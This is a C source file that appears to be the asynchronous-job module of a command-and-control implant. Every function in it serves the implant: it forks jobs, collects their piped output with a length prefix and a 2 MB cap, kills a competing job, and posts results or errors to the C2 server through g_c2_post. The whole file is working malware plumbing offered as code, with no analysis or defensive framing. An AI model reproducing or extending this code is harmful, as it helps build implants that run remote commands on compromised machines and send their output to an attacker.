#define _GNU_SOURCE
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <errno.h>
#include <sys/wait.h>
#include <stdint.h>
#include <signal.h>

#include "tengu.h"

#define ASYNC_JOB_MAX_OUT (2 * 1024 * 1024)

typedef struct {
    int      active;
    pid_t    pid;
    int      pipe_r;
    uint32_t req_id;
} AsyncJob;

static AsyncJob g_async = { .pipe_r = -1 };

int async_job_active(void)
{
    return g_async.active && g_async.pid > 0;
}

static void async_job_clear(void)
{
    if ( g_async.pipe_r >= 0 ) {
        close(g_async.pipe_r);
        g_async.pipe_r = -1;
    }
    g_async.pid    = -1;
    g_async.req_id = 0;
    g_async.active = 0;
}

static char* async_job_read_pipe(int fd, size_t max_out, int* truncated)
{
    uint8_t len_buf[4];
    ssize_t n = read(fd, len_buf, 4);
    if ( n < 0 || n == 0 ) {
        if ( truncated )
            *truncated = 0;
        return strdup("");
    }
    if ( n < 4 ) {
        if ( truncated )
            *truncated = 0;
        return strdup("");
    }

    uint32_t len = (uint32_t)len_buf[0]
                 | ((uint32_t)len_buf[1] << 8)
                 | ((uint32_t)len_buf[2] << 16)
                 | ((uint32_t)len_buf[3] << 24);

    if ( len > max_out ) {
        len = (uint32_t)max_out;
        if ( truncated )
            *truncated = 1;
    } else if ( truncated ) {
        *truncated = 0;
    }

    char* out = malloc((size_t)len + 1);
    if ( !out )
        return NULL;

    size_t got = 0;
    while ( got < len ) {
        ssize_t r = read(fd, out + got, len - got);
        if ( r <= 0 )
            break;
        got += (size_t)r;
    }
    out[got] = '\0';
    return out;
}

void async_job_poll(void)
{
    if ( !async_job_active() )
        return;

    int status = 0;
    pid_t r = waitpid(g_async.pid, &status, WNOHANG);
    if ( r == 0 )
        return;

    int tr = 0;
    char* out = async_job_read_pipe(g_async.pipe_r, ASYNC_JOB_MAX_OUT, &tr);
    uint32_t req_id = g_async.req_id;
    async_job_clear();

    if ( !out ) {
        Buf* pkt = build_output_packet(req_id, COMMAND_ERROR, "async: failed to read job output");
        g_c2_post(pkt->data, pkt->size, NULL, NULL);
        buf_free(pkt);
        return;
    }

    uint32_t cmd = COMMAND_OUTPUT;
    if ( r < 0 || !WIFEXITED(status) || WEXITSTATUS(status) != 0 )
        cmd = COMMAND_ERROR;

    if ( tr && strlen(out) + 24 < ASYNC_JOB_MAX_OUT )
        strncat(out, "\n[async] output truncated\n", ASYNC_JOB_MAX_OUT - strlen(out) - 1);

    if ( out[0] == '\0' ) {
        free(out);
        out = strdup(cmd == COMMAND_OUTPUT ? "[async] job completed (no output)"
                                           : "[async] job failed");
    }

    Buf* pkt = build_output_packet(req_id, cmd, out);
    g_c2_post(pkt->data, pkt->size, NULL, NULL);
    buf_free(pkt);
    free(out);
}

void async_job_child_send(int write_fd, int exit_code, const char* text)
{
    const char* msg = text ? text : "";
    uint32_t len = (uint32_t)strlen(msg);
    if ( len > ASYNC_JOB_MAX_OUT )
        len = ASYNC_JOB_MAX_OUT;

    uint8_t hdr[4] = {
        (uint8_t)(len & 0xff),
        (uint8_t)((len >> 8) & 0xff),
        (uint8_t)((len >> 16) & 0xff),
        (uint8_t)((len >> 24) & 0xff),
    };
    (void)write(write_fd, hdr, 4);
    if ( len > 0 )
        (void)write(write_fd, msg, len);
    close(write_fd);
    _exit(exit_code);
}

int async_job_start_parent(uint32_t req_id, pid_t pid, int pipe_read_fd)
{
    if ( async_job_active() ) {
        close(pipe_read_fd);
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        Buf* pkt = build_output_packet(req_id, COMMAND_ERROR,
            "async: another job is still running (wait for it to finish)");
        g_c2_post(pkt->data, pkt->size, NULL, NULL);
        buf_free(pkt);
        return -1;
    }

    g_async.active  = 1;
    g_async.pid     = pid;
    g_async.pipe_r  = pipe_read_fd;
    g_async.req_id  = req_id;
    return 0;
}

void async_job_reply_busy(uint32_t req_id)
{
    Buf* pkt = build_output_packet(req_id, COMMAND_ERROR,
        "async: another job is still running (wait for it to finish)");
    g_c2_post(pkt->data, pkt->size, NULL, NULL);
    buf_free(pkt);
}